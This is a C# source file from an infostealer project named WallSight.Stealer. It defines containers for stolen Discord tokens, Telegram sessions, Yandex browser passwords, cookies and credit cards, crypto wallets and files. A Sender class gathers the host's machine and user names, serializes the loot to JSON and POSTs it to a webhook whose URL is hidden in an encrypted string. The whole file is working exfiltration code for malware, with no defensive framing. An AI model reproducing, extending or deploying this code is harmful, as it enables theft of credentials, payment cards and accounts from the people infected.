using System.Text;
using System.Text.Json;
using System.Text.Json.Serialization;
using WallSight.Stealer.Core;
using WallSight.Stealer.Network;
using WallSight.Stealer.Utils;

namespace WallSight.Stealer.Network
{
    public sealed class SystemInfo
    {
        public string MachineName { get; set; } = string.Empty;
        public string UserName { get; set; } = string.Empty;
        public string OsVersion { get; set; } = string.Empty;
    }

    public sealed class DiscordData
    {
        public List<string> Tokens { get; set; } = [];
        public List<string> Errors { get; set; } = [];
    }

    public sealed class TelegramData
    {
        public string Session { get; set; } = string.Empty;
        public List<string> Errors { get; set; } = [];
    }

    public sealed class FilesData
    {
        public string Files { get; set; } = string.Empty;
        public int FilesCount { get; set; }
        public List<string> Errors { get; set; } = [];
    }

    public sealed class CryptoData
    {
        public Dictionary<string, string> Wallets { get; set; } = [];
        public Dictionary<string, string> Errors { get; set; } = [];
    }

    public sealed class YandexData
    {
        public List<YandexLoginData> Passwords { get; set; } = [];
        public List<YandexCookies> Cookies { get; set; } = [];
        public List<YandexCards> CreditCards { get; set; } = [];
        public List<string> Errors { get; set; } = [];
    }

    public sealed class Payload
    {
        public DateTime Timestamp { get; set; }
        public SystemInfo System { get; set; } = new();
        public DiscordData Discord { get; set; } = new();
        public TelegramData Telegram { get; set; } = new();
        public FilesData Files { get; set; } = new();
        public CryptoData Crypto { get; set; } = new();
        public YandexData Yandex { get; set; } = new();
    }

    public static class Sender
    {
        private static readonly HttpClient _httpClient = new();

        public static async Task SendToServer()
        {
            try
            {
                var payload = new Payload
                {
                    Timestamp = DateTime.Now,
                    System = new SystemInfo
                    {
                        MachineName = Environment.MachineName,
                        UserName = Environment.UserName,
                        OsVersion = Environment.OSVersion.VersionString,
                    },
                    Discord = new DiscordData
                    {
                        Tokens = Collector.DiscordTokens,
                        Errors = Collector.DiscordErrors,
                    },
                    Telegram = new TelegramData
                    {
                        Session = Collector.TelegramSession,
                        Errors = Collector.TelegramErrors,
                    },
                    // Files = new FilesData
                    // {
                    //     Files = Collector.GrabbedFiles,
                    //     FilesCount = Collector.GrabbedFilesCount,
                    //     Errors = Collector.GrabbedFilesErrors,
                    // },
                    // Crypto = new CryptoData
                    // {
                    //     Wallets = Collector.CryptoWallets,
                    //     Errors = Collector.WalletsErrors,
                    // },
                    Yandex = new YandexData
                    {
                        Passwords = Collector.YandexLoginData,
                        Cookies = Collector.YandexCookies,
                        CreditCards = Collector.YandexCards,
                        Errors = Collector.YandexErrors,
                    },
                };

                string json = JsonSerializer.Serialize(payload, PayloadContext.Default.Payload);
                string data = Environment.CurrentDirectory;

                string webHookUrl = StringCipher.Decrypt(
                    "HjYTRgEPF1YBJwVeHVpTVwUrE1NdDAFAFHMDAEMYDk5PckoCEFMLVE51UwJfBQhAFyEEVEQCW0hC"
                );

                var content = new StringContent(json, Encoding.UTF8, "application/json");
                HttpResponseMessage response = await _httpClient.PostAsync(webHookUrl, content);
                response.EnsureSuccessStatusCode();
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[Sender] Error: {ex.Message}");
            }
        }
    }
}

[JsonSerializable(typeof(Payload))]
[JsonSerializable(typeof(YandexLoginData))]
[JsonSerializable(typeof(YandexCookies))]
[JsonSerializable(typeof(YandexCards))]
[JsonSerializable(typeof(SystemInfo))]
[JsonSerializable(typeof(DiscordData))]
[JsonSerializable(typeof(TelegramData))]
[JsonSerializable(typeof(FilesData))]
[JsonSerializable(typeof(CryptoData))]
[JsonSerializable(typeof(YandexData))]
public partial class PayloadContext : JsonSerializerContext { }
